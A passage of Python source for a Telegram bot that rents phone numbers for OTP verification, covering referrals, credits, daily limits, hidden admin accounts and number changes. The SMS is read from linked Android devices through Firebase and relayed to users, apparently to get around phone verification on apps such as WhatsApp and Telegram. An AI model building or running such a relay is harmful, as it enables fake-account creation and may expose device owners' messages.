            user_refs = user_data.get("referrals", 0)
            is_admin_user = (chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS or is_admin)

            # Strict admin guard for anyapp
            if app_key == "anyapp" and not is_admin_user:
                await query.answer("❌ AnyApp is restricted to Admins only.", show_alert=True)
                return

            req_refs = APP_REFERRAL_REQ.get(app_key, 0)
            app_cost = APP_COSTS.get(app_key, 0)
            is_ref_unlocked = False
            is_free_app_otp = False
            deduct_refs = 0
            final_cost = 0

            # 0. Check Service Disabled / Out of Stock (Enforce for all users)
            if app_key in DISABLED_APPS:
                app_name_show = APP_NAMES.get(app_key, app_key)
                out_of_stock_text = (
                    f'<tg-emoji emoji-id="5967619945532494648">❌</tg-emoji> <b>SERVICE TEMPORARILY OUT OF STOCK</b>\n'
                    f"━━━━━━━━━━━━━━━━━━\n"
                    f"Numbers for <b>{app_name_show}</b> are temporarily out of stock right now.\n\n"
                    f"They will be added back shortly! Please check back in a little while or try another service from the menu.\n"
                    f"━━━━━━━━━━━━━━━━━━\n"
                    f"<i>Thank you for your patience!</i>"
                )
                kb_oos = InlineKeyboardMarkup([
                    [InlineKeyboardButton("🔄 Check Again", callback_data=f"app_sel:{app_key}", icon_custom_emoji_id="5370715282044100355")],
                    [InlineKeyboardButton("📱 Try Another Service", callback_data="app_menu", icon_custom_emoji_id="5474348994605891991")],
                    [InlineKeyboardButton("Back to Menu", callback_data="close_msg", icon_custom_emoji_id="5967619945532494648")]
                ])
                await query.answer("Numbers for this service are temporarily out of stock right now. They will be added back shortly!", show_alert=True)
                await safe_edit(query, out_of_stock_text, reply_markup=kb_oos)
                return

            # 0.1 Check Active Session: Ek baar me sirf ek number!
            cleanup_expired_sessions()
            now_check = time.time()
            existing_sess = ACTIVE_APP_SESSIONS.get(chat_id)
            old_app_sess = None
            old_dev_sess = None
            if existing_sess and existing_sess.get("expires_at", 0) > now_check:
                curr_app_name = existing_sess.get("app_name", "Service")
                curr_num = existing_sess.get("number", "Active Number")
                curr_dev = existing_sess.get("device_id", "")
                curr_key = existing_sess.get("app_key", "")

                # If user selected the EXACT SAME app again, auto-change number seamlessly!
                if curr_key == app_key:
                    old_app_sess = dict(existing_sess)
                    old_dev_sess = dict(DEVICE_SESSIONS.get(chat_id, {}))
                    ACTIVE_APP_SESSIONS.pop(chat_id, None)
                    DEVICE_SESSIONS.pop(chat_id, None)
                else:
                    rem_seconds = int(existing_sess.get("expires_at", 0) - now_check)
                    rem_min = max(1, rem_seconds // 60)

                    text_already_active = (
                        f'<tg-emoji emoji-id="5465665476971471368">⚠️</tg-emoji> <b>ACTIVE NUMBER ALREADY IN USE</b>\n'
                        f"━━━━━━━━━━━━━━━━━━\n"
                        f"Aapke paas pehle se ek number active hai:\n\n"
                        f"• <b>Service:</b> {curr_app_name}\n"
                        f"• <b>Number:</b> <code>{curr_num}</code>\n"
                        f"• <b>Remaining Time:</b> {rem_min} minute(s)\n\n"
                        f"<i>🔒 Ek baar me sirf ek number mil sakta hai.\n"
                        f"Is number ka OTP milne ke baad ye automatic hat jayega aur aap agla number le payenge.\n"
                        f"Agar OTP nahi aa raha toh neeche Cancel karke naya number le sakte hain.</i>\n"
                        f"━━━━━━━━━━━━━━━━━━"
                    )
                    kb_already_active = InlineKeyboardMarkup([
                        [InlineKeyboardButton(f"📋 Copy Number: {curr_num}", callback_data=f"cp:{curr_num}", icon_custom_emoji_id="6071083332576218598")],
                        [
                            InlineKeyboardButton("🔄 Change Number", callback_data=f"app_change:{curr_key}:{curr_dev}", icon_custom_emoji_id="5370715282044100355"),
                            InlineKeyboardButton("❌ Cancel This Number", callback_data="app_cancel", icon_custom_emoji_id="5967619945532494648")
                        ],
                        [InlineKeyboardButton("Back to Menu", callback_data="app_menu", icon_custom_emoji_id="5967619945532494648")]
                    ])
                    try: await query.answer("⚠️ Pehle active number ka OTP aane dein ya Cancel karein.", show_alert=True)
                    except Exception: pass
                    await safe_edit(query, text_already_active, reply_markup=kb_already_active)
                    return

            if not is_admin_user:

                # 1. Check Referral Requirement for Referral Apps (e.g. Telegram: 5, WhatsApp: 10, etc.)
                if req_refs > 0:
                    if user_refs >= req_refs:
                        is_ref_unlocked = True
                        deduct_refs = req_refs
                        final_cost = 0
                    elif app_cost > 0 and is_credit_override and bal >= app_cost and app_key != "telegram":
                        # For other paid apps with credit override allowed (Telegram strictly requires referrals!)
                        final_cost = app_cost
                        deduct_refs = 0
                    else:
                        app_name_show = APP_NAMES.get(app_key, app_key)
                        app_eid, app_char = APP_EMOJIS.get(app_key, ("5474348994605891991", "📱"))
                        needed_refs = req_refs - user_refs

                        text_ref_need = (
                            f'<tg-emoji emoji-id="5967619945532494648">❌</tg-emoji> <b>REFERRAL REQUIREMENT — {app_name_show.upper()}</b>\n'
                            f"━━━━━━━━━━━━━━━━━━\n"
                            f'<tg-emoji emoji-id="{app_eid}">{app_char}</tg-emoji> <b>Service:</b> <b>{app_name_show}</b>\n'
                            f'<tg-emoji emoji-id="5411231181721070461">🎁</tg-emoji> <b>Required:</b> <b>{req_refs} Referrals per OTP</b>\n\n'
                            f'<tg-emoji emoji-id="5409150424684982963">👥</tg-emoji> <b>Your Referral Balance:</b> <code>{user_refs} Referrals</code>\n'
                            f'<tg-emoji emoji-id="5042264341051605743">💡</tg-emoji> <i>Bina {req_refs} referrals ke {app_name_show} number nahi milega! Invite <b>{needed_refs} more friend(s)</b> using your referral link to unlock!</i>\n'
                            f"━━━━━━━━━━━━━━━━━━\n"
                            f'<i>ℹ️ Note: {req_refs} referrals will be deducted from your balance once the OTP arrives.</i>'
                        )
                        kb_ref_rows = [
                            [InlineKeyboardButton("🎁 Refer & Earn (Get Link)", callback_data="referral_info", icon_custom_emoji_id="5411231181721070461")]
                        ]
                        if app_cost > 0 and bal >= app_cost and app_key != "telegram":
                            kb_ref_rows.append([InlineKeyboardButton(f"Unlock with {app_cost} Credits (Balance: {bal})", callback_data=f"app_sel_credit:{app_key}", icon_custom_emoji_id="5408854995359524419")])
                        kb_ref_rows.append([
                            InlineKeyboardButton("Buy Balance (Admin)", url=OWNER_CONTACT_URL, icon_custom_emoji_id="5408854995359524419"),
                            InlineKeyboardButton("Redeem Key", callback_data="redeem_info", icon_custom_emoji_id="5812140282581357069")
                        ])
                        kb_ref_rows.append([InlineKeyboardButton("Back to Apps", callback_data="app_menu", icon_custom_emoji_id="5967619945532494648")])

                        await query.answer(f"❌ Requires {req_refs} referrals! (You have {user_refs}/{req_refs}). Bina referral ke nahi milega!", show_alert=True)
                        await safe_edit(query, text_ref_need, reply_markup=InlineKeyboardMarkup(kb_ref_rows))
                        return

                # 2. Check Paid Apps (if cost > 0 and either no referral req or credit override chosen)
                if not is_ref_unlocked and app_cost > 0:
                    if bal < app_cost:
                        app_name_show = APP_NAMES.get(app_key, app_key)
                        text_ins = (
                            f'<tg-emoji emoji-id="5967619945532494648">❌</tg-emoji> <b>INSUFFICIENT BALANCE</b>\n'
                            f"━━━━━━━━━━━━━━━━━━\n"
                            f"You need at least <b>{app_cost} Credits</b> to get an OTP number for <b>{app_name_show}</b>.\n\n"
                            f'<tg-emoji emoji-id="5408854995359524419">💰</tg-emoji> <b>Your Balance:</b> {bal} Credits\n'
                            f'<tg-emoji emoji-id="5812140282581357069">🔑</tg-emoji> <b>Add Credits:</b> Credits can strictly be added using <b>Redeem Key</b> (<code>/redeem</code>)!\n'
                            f'<tg-emoji emoji-id="5381868856845302896">⚡</tg-emoji> <b>Or Buy Balance:</b> Contact Admin directly.'
                        )
                        kb_ins = InlineKeyboardMarkup([
                            [InlineKeyboardButton("Redeem Key", callback_data="redeem_info", icon_custom_emoji_id="5812140282581357069"),
                             InlineKeyboardButton("Buy Balance (Admin)", url=OWNER_CONTACT_URL, icon_custom_emoji_id="5408854995359524419")],
                            [InlineKeyboardButton("Back to Apps", callback_data="app_menu", icon_custom_emoji_id="5967619945532494648")]
                        ])
                        await safe_edit(query, text_ins, reply_markup=kb_ins)
                        return
                    else:
                        final_cost = app_cost
                        deduct_refs = 0

                # 3. Check Free Apps (app_cost == 0 and req_refs == 0):
                # Daily 5 Free OTPs rule! After 5: 1 Credit OR 1 Referral per OTP.
                if not is_ref_unlocked and app_cost == 0:
                    uf = get_user_free_usage(chat_id)
                    used_free = uf.get("app_otps", 0)
                    if used_free < DAILY_FREE_APP_OTP_LIMIT and not (is_credit_override or is_ref_override):
                        is_free_app_otp = True
                        final_cost = 0
                        deduct_refs = 0
                    else:
                        # Free daily limit (5) exhausted!
                        if is_ref_override:
                            if user_refs >= 1:
                                deduct_refs = 1
                                final_cost = 0
                            else:
                                await query.answer("❌ You don't have any referrals! Refer a friend or pay with Credits.", show_alert=True)
                                return
                        elif is_credit_override:
                            if bal >= 1:
                                final_cost = 1
                                deduct_refs = 0
                            else:
                                await query.answer("❌ You have 0 Credits! Redeem a key or pay with Referrals.", show_alert=True)
                                return
                        else:
                            # User clicked standard app button when limit is 5/5
                            if user_refs >= 1 and bal >= 1:
                                app_name_show = APP_NAMES.get(app_key, app_key)
                                prompt_text = (
                                    f'<tg-emoji emoji-id="5215394081911351762">⏰</tg-emoji> <b>DAILY FREE OTP LIMIT REACHED (5/5)</b>\n'
                                    f"━━━━━━━━━━━━━━━━━━\n"
                                    f"Service: <b>{app_name_show}</b>\n\n"
                                    f"You have used all <b>5 Free OTPs</b> for today.\n"
                                    f"Additional OTPs for free apps cost <b>1 Credit</b> OR <b>1 Referral</b> per OTP.\n\n"
                                    f"📊 <b>Your Balance:</b>\n"
                                    f"• Referrals: <code>{user_refs} Referrals</code>\n"
                                    f"• Credits: <code>{bal} Credits</code>\n\n"
                                    f"<i>(Deducted ONLY after the OTP is received!)</i>\n\n"
                                    f"<b>Select payment method to unlock:</b>"
                                )
                                kb_choice = InlineKeyboardMarkup([
                                    [InlineKeyboardButton(f"🎁 Pay 1 Referral (Balance: {user_refs})", callback_data=f"app_sel_ref:{app_key}", icon_custom_emoji_id="5411231181721070461", style="primary")],
                                    [InlineKeyboardButton(f"💳 Pay 1 Credit (Balance: {bal})", callback_data=f"app_sel_credit:{app_key}", icon_custom_emoji_id="5408854995359524419", style="primary")],
                                    [InlineKeyboardButton("Back to Apps", callback_data="app_menu", icon_custom_emoji_id="5967619945532494648")]
                                ])
                                await safe_edit(query, prompt_text, reply_markup=kb_choice)
                                return
                            elif user_refs >= 1:
                                deduct_refs = 1
                                final_cost = 0
                            elif bal >= 1:
                                final_cost = 1
                                deduct_refs = 0
                            else:
                                # Both 0
                                app_name_show = APP_NAMES.get(app_key, app_key)
                                text_quota = (
                                    f'<tg-emoji emoji-id="5967619945532494648">❌</tg-emoji> <b>DAILY FREE OTP LIMIT EXHAUSTED (5/5)</b>\n'
                                    f"━━━━━━━━━━━━━━━━━━\n"
                                    f"You have used your free limit of <b>5 Free OTPs</b> for today.\n\n"
                                    f"Additional OTPs for <b>{app_name_show}</b> require <b>1 Credit</b> OR <b>1 Referral</b> per OTP.\n\n"
                                    f"📊 <b>Your Balance:</b>\n"
                                    f"• Credits: <code>0 Credits</code>\n"
                                    f"• Referrals: <code>0 Referrals</code>\n\n"
                                    f'<tg-emoji emoji-id="5042264341051605743">💡</tg-emoji> <b>Unlock more OTPs right now:</b>\n'
                                    f"• <b>Invite 1 friend</b> using your referral link to earn 1 Referral OTP!\n"
                                    f"• Or recharge <b>Credits</b> via Redeem Key (<code>/redeem</code>) or Contact Admin.\n"
                                    f"━━━━━━━━━━━━━━━━━━"
                                )
                                kb_quota = InlineKeyboardMarkup([
                                    [InlineKeyboardButton("🎁 Refer & Earn (Get Link)", callback_data="referral_info", icon_custom_emoji_id="5411231181721070461", style="primary")],
                                    [InlineKeyboardButton("Redeem Key", callback_data="redeem_info", icon_custom_emoji_id="5812140282581357069"),
                                     InlineKeyboardButton("Buy Balance (Admin)", url=OWNER_CONTACT_URL, icon_custom_emoji_id="5408854995359524419")],
                                    [InlineKeyboardButton("Back to Apps", callback_data="app_menu", icon_custom_emoji_id="5967619945532494648")]
                                ])
                                await query.answer("❌ Daily limit reached (5/5). Requires 1 Credit or 1 Referral.", show_alert=True)
                                await safe_edit(query, text_quota, reply_markup=kb_quota)
                                return

            app_name = APP_NAMES.get(app_key, app_key)
            app_eid, app_char = APP_EMOJIS.get(app_key, ("5474348994605891991", "📱"))

            # Instant UI feedback (0ms lag!)
            await safe_edit(
                query,
                f'<tg-emoji emoji-id="{app_eid}">{app_char}</tg-emoji> <b>ALLOCATING FRESH {app_name.upper()} NUMBER...</b>\n'
                f"━━━━━━━━━━━━━━━━━━\n"
                f"⚡ <i>Selecting 100% verified active SIM with live SMS connectivity...</i>\n"
                f"⌛ <i>Please wait a moment...</i>"
            )

            chosen_dev, target_num, op_name = await allocate_app_number(app_key, chat_id, users_db=users_db)
            if not chosen_dev or not target_num:
                if old_app_sess is not None:
                    ACTIVE_APP_SESSIONS[chat_id] = old_app_sess
                    if old_dev_sess is not None:
                        DEVICE_SESSIONS[chat_id] = old_dev_sess
                    tlog(f"♻️ Restored previous {app_key} session for {chat_id} after failed re-allocation.")
                msg = "⚠️ No unoccupied Telegram numbers currently available. Please try again shortly or use another app." if app_key == "telegram" else "⚠️ No active number available right now for this service. Please try another app."
                try: await query.answer(msg, show_alert=True)
                except Exception: pass
                await safe_edit(
                    query,
                    f'<tg-emoji emoji-id="5967619945532494648">❌</tg-emoji> <b>NO FRESH NUMBER AVAILABLE RIGHT NOW</b>\n'
                    f"━━━━━━━━━━━━━━━━━━\n"
                    f"{msg}\n\n"
                    f"<i>Please try again in a few moments or choose another service from the menu.</i>",
                    reply_markup=InlineKeyboardMarkup([
                        [InlineKeyboardButton("🔄 Try Again", callback_data=f"app_sel:{app_key}", icon_custom_emoji_id="5370715282044100355")],
                        [InlineKeyboardButton("📱 Other Services", callback_data="app_menu", icon_custom_emoji_id="5474348994605891991")],
                        [InlineKeyboardButton("Back to Menu", callback_data="close_msg", icon_custom_emoji_id="5967619945532494648")]
                    ])
                )
                return

            if old_app_sess is not None:
                old_num = old_app_sess.get("number")
                if old_num:
                    d10 = re.sub(r'\D', '', str(old_num))[-10:]
                    TEMP_SKIPPED_NUMBERS[d10] = time.time() + 900
                    tlog(f"🔄 Temporarily skipped {old_num} for 15m on auto-change re-selection.")

            now_alloc = time.time()
            duration = 1800 if (app_key == "anyapp" and is_admin_user) else APP_SESSION_DURATION

            if is_ref_unlocked:
                charge_display = f"FREE (Cost: {req_refs} Referrals deducted after OTP)"
            elif deduct_refs > 0:
                charge_display = f"1 Referral (Deducted after OTP | Daily free limit exceeded)"
            elif not is_admin_user and final_cost > 0:
                charge_display = f"{final_cost} Credit{'s' if final_cost > 1 else ''} (Deducted after OTP)"
            elif is_admin_user:
                charge_display = "ADMIN UNLIMITED (0 Credits)"
            else:
                uf = get_user_free_usage(chat_id)
                used_now = uf.get("app_otps", 0) + 1
                charge_display = f"FREE ({used_now}/{DAILY_FREE_APP_OTP_LIMIT} Today)"

            ACTIVE_APP_SESSIONS[chat_id] = {
                "app_key": app_key,
                "app_name": APP_NAMES.get(app_key, app_key),
                "device_id": chosen_dev.id,
                "number": target_num,
                "operator": op_name,
                "started_at": now_alloc,
                "expires_at": now_alloc + duration,
                "cost": final_cost,
                "deduct_refs": deduct_refs,
                "is_ref_unlocked": is_ref_unlocked,
                "is_free_app_otp": is_free_app_otp if not is_admin_user else False,
                "otp_received": False,
                "bot_token": bot_token,
                "msg_id": getattr(query.message, "message_id", None) if getattr(query, "message", None) else None,
            }
            DEVICE_SESSIONS[chat_id] = {
                "device_id": chosen_dev.id,
                "sms_path": getattr(chosen_dev, "sms_path", f"messages/{chosen_dev.id}"),
                "base_url": getattr(chosen_dev, "base_url", ""),
                "db_tag": getattr(chosen_dev, "db_tag", ""),
                "name": getattr(chosen_dev, "name", "Android"),
                "numbers": [target_num],
                "operators": {"numbers": {target_num: op_name}},
                "bot_token": bot_token,
                "connected_at": now_alloc,
                "expires_at": now_alloc + duration,
                "app_key": app_key,
            }
            ACTIVE_DEVICE_MAP[chosen_dev.id] = chosen_dev
            PAUSED_USERS.discard(chat_id)
            INITIALIZED_POLL_DEVS.add(chosen_dev.id)
            try:
                ex_sms = await fb_get(f"{chosen_dev.sms_path}?orderBy=%22%24key%22&limitToLast=30", chosen_dev.base_url)
                if isinstance(ex_sms, dict):
                    for k in ex_sms.keys():
                        seen_ids.add(seen_key(chosen_dev.id, str(k)))
            except Exception:
                pass

            app_name = APP_NAMES.get(app_key, app_key)
            app_eid, app_char = APP_EMOJIS.get(app_key, ("5474348994605891991", "📱"))
            mins_val = 30 if duration == 1800 else (duration // 60)
            charge_display = f"{app_cost} Credits (Deducted ONLY after OTP received)" if app_cost > 0 else "FREE (0 Credits)"
            text_num = (
                f'<tg-emoji emoji-id="{app_eid}">{app_char}</tg-emoji> <b>{app_name.upper()} NUMBER ALLOCATED</b>\n'
                f"━━━━━━━━━━━━━━━━━━\n"
                f'<tg-emoji emoji-id="{app_eid}">{app_char}</tg-emoji> <b>Service Selected:</b> <b>{app_name}</b>\n'
                f'<tg-emoji emoji-id="{app_eid}">{app_char}</tg-emoji> <b>Phone Number:</b> <code>{target_num}</code>\n'
                f'<tg-emoji emoji-id="5424972470023104089">📶</tg-emoji> <b>Carrier / SIM:</b> {op_name}\n'
                f'<tg-emoji emoji-id="5408854995359524419">💎</tg-emoji> <b>Charge:</b> {charge_display}\n'
                f'<tg-emoji emoji-id="5296482716567495148">⌛</tg-emoji> <b>Validity:</b> {mins_val} Minutes (Live Listening)\n'
                f"━━━━━━━━━━━━━━━━━━\n"
                f'<blockquote expandable><tg-emoji emoji-id="5260291556899831755">💬</tg-emoji> <b>Instructions:</b>\n'
                f'1. Copy this number: <code>{target_num}</code>\n'
                f'2. Enter it into <b>{app_name}</b> and request OTP.\n'
                f'3. Live OTP will be delivered directly here in Quote format with 1-click copy.\n'
                f'<i>🔒 Only {app_name} OTP will be forwarded to you.</i></blockquote>\n\n'
                f'<tg-emoji emoji-id="{app_eid}">{app_char}</tg-emoji> <b>Waiting for {app_name} OTP...</b>'
            )
            kb_num = InlineKeyboardMarkup([
                [InlineKeyboardButton(f"📋 Copy Number: {target_num}", callback_data=f"cp:{target_num}", icon_custom_emoji_id="6071083332576218598")],
                [
                    InlineKeyboardButton("🔄 Change Number", callback_data=f"app_change:{app_key}:{chosen_dev.id}", icon_custom_emoji_id="5370715282044100355"),
                    InlineKeyboardButton("⚡ Hype (10 Stars)", callback_data=f"app_hype:{chosen_dev.id}", icon_custom_emoji_id="5368689436164923360")
                ],
                [
                    InlineKeyboardButton("❌ Cancel", callback_data="app_cancel", icon_custom_emoji_id="5967619945532494648")
                ]
            ])
            await safe_edit(query, text_num, reply_markup=kb_num)
            return

        if data.startswith("app_change:"):
            parts = data.split(":")
            app_key = parts[1]
            old_dev_id = parts[2] if len(parts) > 2 else ""

            is_admin_user = (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS)

            if app_key == "anyapp" and not is_admin_user:
                await query.answer("❌ AnyApp is restricted to Admins only.", show_alert=True)
                return

            if app_key in DISABLED_APPS:
                ACTIVE_APP_SESSIONS.pop(chat_id, None)
                DEVICE_SESSIONS.pop(chat_id, None)
                await query.answer("🔴 This service is currently Out of Stock!", show_alert=True)
                text_apps = build_app_menu_text(chat_id)
                kb_apps = build_app_menu_keyboard(is_admin_user, chat_id=chat_id)
                await safe_edit(query, text_apps, reply_markup=kb_apps)
                return

            now_c = time.time()
            old_session = ACTIVE_APP_SESSIONS.get(chat_id)
            # CRITICAL SESSION CHECK: Must have an active, non-expired session of this exact app that hasn't received OTP yet!
            if not old_session or old_session.get("expires_at", 0) <= now_c or old_session.get("otp_received"):
                await query.answer("⚠️ Session completed ya expire ho chuka hai! Naya number lene ke liye menu se service choose karein.", show_alert=True)
                text_apps = build_app_menu_text(chat_id)
                kb_apps = build_app_menu_keyboard(is_admin_user, chat_id=chat_id)
                await safe_edit(query, text_apps, reply_markup=kb_apps)
                return

            if old_session.get("app_key") != app_key:
                await query.answer("❌ Invalid request: App mismatch! Pehle cancel karein.", show_alert=True)
                return

            user_data = users_db.setdefault(chat_id, _new_user_record(query.from_user))
            user_refs = user_data.get("referrals", 0)
            req_refs = APP_REFERRAL_REQ.get(app_key, 0)

            # Strict referral requirement re-check on Change Number:
            if not is_admin_user and req_refs > 0:
                if user_refs < req_refs:
                    await query.answer(f"❌ Requires {req_refs} referrals! (You have {user_refs}/{req_refs}). Bina referral ke nahi hoga!", show_alert=True)
                    text_apps = build_app_menu_text(chat_id)
                    kb_apps = build_app_menu_keyboard(False, chat_id=chat_id)
                    await safe_edit(query, text_apps, reply_markup=kb_apps)
                    return

            old_num = old_session.get("number")

            app_name = APP_NAMES.get(app_key, app_key)
            app_eid, app_char = APP_EMOJIS.get(app_key, ("5474348994605891991", "📱"))

            # Instant UI feedback (0ms lag!)
            await safe_edit(
                query,
                f'<tg-emoji emoji-id="{app_eid}">{app_char}</tg-emoji> <b>CHANGING {app_name.upper()} NUMBER...</b>\n'
                f"━━━━━━━━━━━━━━━━━━\n"
                f"🔄 <i>Blacklisting old number & finding 100% fresh active SIM...</i>\n"
                f"⌛ <i>Please wait a moment...</i>"
            )

            new_dev, new_num, new_op = await allocate_app_number(app_key, chat_id, exclude_device_ids={old_dev_id}, users_db=users_db)
            if not new_dev or not new_num:
                msg = "⚠️ No unoccupied Telegram numbers currently available. Please try again shortly or use another app." if app_key == "telegram" else "⚠️ No other device available right now. Please wait or try another app."
                tlog(f"⚠️ Change-number failed for {app_key} user {chat_id}; old session kept intact.")
                try: await query.answer(msg, show_alert=True)
                except Exception: pass
                await safe_edit(
                    query,
                    f'<tg-emoji emoji-id="5967619945532494648">❌</tg-emoji> <b>NO OTHER NUMBER AVAILABLE RIGHT NOW</b>\n'
                    f"━━━━━━━━━━━━━━━━━━\n"
                    f"{msg}\n\n"
                    f"<i>Please try again in a few moments or choose another service from the menu.</i>",
                    reply_markup=InlineKeyboardMarkup([
                        [InlineKeyboardButton("🔄 Try Again", callback_data=f"app_sel:{app_key}", icon_custom_emoji_id="5370715282044100355")],
                        [InlineKeyboardButton("📱 Other Services", callback_data="app_menu", icon_custom_emoji_id="5474348994605891991")],
                        [InlineKeyboardButton("Back to Menu", callback_data="close_msg", icon_custom_emoji_id="5967619945532494648")]
                    ])
                )
                return

            if old_num and app_key:
                d10 = re.sub(r'\D', '', str(old_num))[-10:]
                TEMP_SKIPPED_NUMBERS[d10] = time.time() + 900
                tlog(f"🔄 Temporarily skipped {old_num} for 15m on user change request.")

            now_alloc = time.time()
            ACTIVE_APP_SESSIONS.setdefault(chat_id, {}).update({
                "app_key": app_key,
                "app_name": APP_NAMES.get(app_key, app_key),
                "device_id": new_dev.id,
                "number": new_num,
                "operator": new_op,
                "started_at": now_alloc,
                "expires_at": now_alloc + APP_SESSION_DURATION,
                "cost": old_session.get("cost", 0),
                "deduct_refs": req_refs if (req_refs > 0 and not is_admin_user) else old_session.get("deduct_refs", 0),
                "is_ref_unlocked": True if (req_refs > 0 and not is_admin_user) else old_session.get("is_ref_unlocked", False),
                "is_free_app_otp": old_session.get("is_free_app_otp", False),
                "otp_received": False,
                "bot_token": bot_token,
                "msg_id": getattr(query.message, "message_id", None) if getattr(query, "message", None) else None,
            })
            DEVICE_SESSIONS[chat_id] = {
                "device_id": new_dev.id,
                "sms_path": getattr(new_dev, "sms_path", f"messages/{new_dev.id}"),
                "base_url": getattr(new_dev, "base_url", ""),
                "db_tag": getattr(new_dev, "db_tag", ""),
                "name": getattr(new_dev, "name", "Android"),
                "numbers": [new_num],
                "operators": {"numbers": {new_num: new_op}},
                "bot_token": bot_token,
                "connected_at": now_alloc,
                "expires_at": now_alloc + APP_SESSION_DURATION,
                "app_key": app_key,
            }
            ACTIVE_DEVICE_MAP[new_dev.id] = new_dev
            PAUSED_USERS.discard(chat_id)
            INITIALIZED_POLL_DEVS.add(new_dev.id)
            try:
                ex_sms = await fb_get(f"{new_dev.sms_path}?orderBy=%22%24key%22&limitToLast=30", new_dev.base_url)
                if isinstance(ex_sms, dict):
                    for k in ex_sms.keys():
                        seen_ids.add(seen_key(new_dev.id, str(k)))
            except Exception:
                pass

            app_name = APP_NAMES.get(app_key, app_key)
            app_eid, app_char = APP_EMOJIS.get(app_key, ("5474348994605891991", "📱"))
            if old_session.get("is_ref_unlocked"):
                req_refs = APP_REFERRAL_REQ.get(app_key, 0)
                charge_display = f"FREE (Cost: {req_refs} Referrals deducted after OTP)"
            elif old_session.get("deduct_refs", 0) > 0:
                charge_display = "1 Referral (Deducted after OTP | Daily limit exceeded)"
            elif old_session.get("cost", 0) > 0 and not is_admin_user:
                charge_display = f"{old_session.get('cost')} Credit(s) (Deducted after OTP)"
            elif is_admin_user:
                charge_display = "ADMIN UNLIMITED (0 Credits)"
            else:
                charge_display = "FREE (0 Credits)"
            text_num = (
                f'<tg-emoji emoji-id="{app_eid}">{app_char}</tg-emoji> <b>{app_name.upper()} NUMBER CHANGED &amp; ALLOCATED</b>\n'
                f"━━━━━━━━━━━━━━━━━━\n"
                f'<tg-emoji emoji-id="{app_eid}">{app_char}</tg-emoji> <b>Service Selected:</b> <b>{app_name}</b>\n'
                f'<tg-emoji emoji-id="{app_eid}">{app_char}</tg-emoji> <b>Phone Number:</b> <code>{new_num}</code>\n'
                f'<tg-emoji emoji-id="5424972470023104089">📶</tg-emoji> <b>Carrier / SIM:</b> {new_op}\n'
                f'<tg-emoji emoji-id="5408854995359524419">💎</tg-emoji> <b>Charge:</b> {charge_display}\n'
                f'<tg-emoji emoji-id="5296482716567495148">⌛</tg-emoji> <b>Validity:</b> {APP_SESSION_DURATION // 60} Minutes (Live Listening)\n'
                f"━━━━━━━━━━━━━━━━━━\n"
                f'<blockquote expandable><tg-emoji emoji-id="5260291556899831755">💬</tg-emoji> <b>Instructions:</b>\n'
                f'1. Copy this number: <code>{new_num}</code>\n'
                f'2. Enter it into <b>{app_name}</b> and request OTP.\n'
                f'3. Live OTP will be delivered directly here in Quote format with 1-click copy.\n'
                f'<i>🔒 Only {app_name} OTP will be forwarded to you.</i></blockquote>\n\n'
                f'<tg-emoji emoji-id="{app_eid}">{app_char}</tg-emoji> <b>Waiting for {app_name} OTP...</b>'
            )
            kb_num = InlineKeyboardMarkup([
                [InlineKeyboardButton(f"📋 Copy Number: {new_num}", callback_data=f"cp:{new_num}", icon_custom_emoji_id="6071083332576218598")],
                [
                    InlineKeyboardButton("🔄 Change Number", callback_data=f"app_change:{app_key}:{new_dev.id}", icon_custom_emoji_id="5370715282044100355"),
                    InlineKeyboardButton("⚡ Hype (10 Stars)", callback_data=f"app_hype:{new_dev.id}", icon_custom_emoji_id="5368689436164923360")
                ],
                [
                    InlineKeyboardButton("❌ Cancel", callback_data="app_cancel", icon_custom_emoji_id="5967619945532494648")
                ]
            ])
            await safe_edit(query, text_num, reply_markup=kb_num)
            return

        if data.startswith("app_hype:"):
            try:
                await query.answer("⭐ Hype Selected! Priority delivery boosted.", show_alert=True)
                try:
                    await ctx.bot.send_invoice(
                        chat_id=chat_id,
                        title="🚀 Hype Speed Boost",
                        description="Boost priority for instant live OTP delivery",
                        payload=f"hype_{chat_id}_{int(time.time())}",
                        currency="XTR",
                        prices=[telegram.LabeledPrice("Hype Speed Boost", 10)],
                        provider_token=""
                    )
                except Exception:
                    pass
            except Exception:
                pass
            return

        if data == "app_cancel":
            ACTIVE_APP_SESSIONS.pop(chat_id, None)
            DEVICE_SESSIONS.pop(chat_id, None)
            await query.answer("❌ Cancelled. No credits deducted.", show_alert=False)
            text_apps = build_app_menu_text(chat_id)
            kb_apps = build_app_menu_keyboard(is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS, chat_id=chat_id)
            await safe_edit(query, text_apps, reply_markup=kb_apps)
            return

        if data == "cmd_status":
            if not (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
                await query.answer("⛔️ Access Denied: Admin only!", show_alert=True)
                return
            user_focus.setdefault(bot_token, {}).pop(chat_id, None)
            devices = await get_all_devices(bot_token)
            online  = sum(1 for d in devices if d.status == "online" and d.has_sms)
            db_counts = {tag: sum(1 for d in devices if d.db_tag == tag) for tag in set(d.db_tag for d in devices)}
            db_lines = "\n".join([f"• 🗄 <b>DB {tag} :</b> <code>{count}</code> devices" for tag, count in db_counts.items()])
            status_text = (
                f"<b>┏━━━━━━━━━━━━━━━━━━━━━━━━┓</b>\n"
                f"<b>┃        📊 BOT STATUS          ┃</b>\n"
                f"<b>┗━━━━━━━━━━━━━━━━━━━━━━━━┛</b>\n\n"
                f"🤖 <b>Bot Engine :</b> <code>Running ✅</code>\n\n"
                f"📱 <b>Total Linked Devices :</b> <code>{len(devices)}</code>\n"
                f"🟢 <b>Online Devices       :</b> <code>{online}</code>\n"
                f"🔴 <b>Offline Devices      :</b> <code>{len(devices) - online}</code>\n\n"
                f"━━━━━━━━━━━━━━━━━━━━━━━━━\n"
                f"🗄 <b>Databases:</b>\n"
                f"{db_lines or '• No databases linked'}\n"
            )
            kb = InlineKeyboardMarkup([
                [InlineKeyboardButton("Refresh Status", callback_data="cmd_status", icon_custom_emoji_id="5370715282044100355", style="primary")],
                [InlineKeyboardButton("Close", callback_data="close_msg", icon_custom_emoji_id="5967619945532494648", style="danger")]
            ])
            await safe_edit(query, status_text, reply_markup=kb)
            return

        if data == "redeem_info":
            pending_action[chat_id] = {"action": "redeem_key"}
            await safe_edit(query,
                f"<b>┏━━━━━━━━━━━━━━━━━━━━━━━━┓</b>\n"
                f'<b>┃        <tg-emoji emoji-id="5420094143089111506">🗝</tg-emoji> REDEEM KEY          ┃</b>\n'
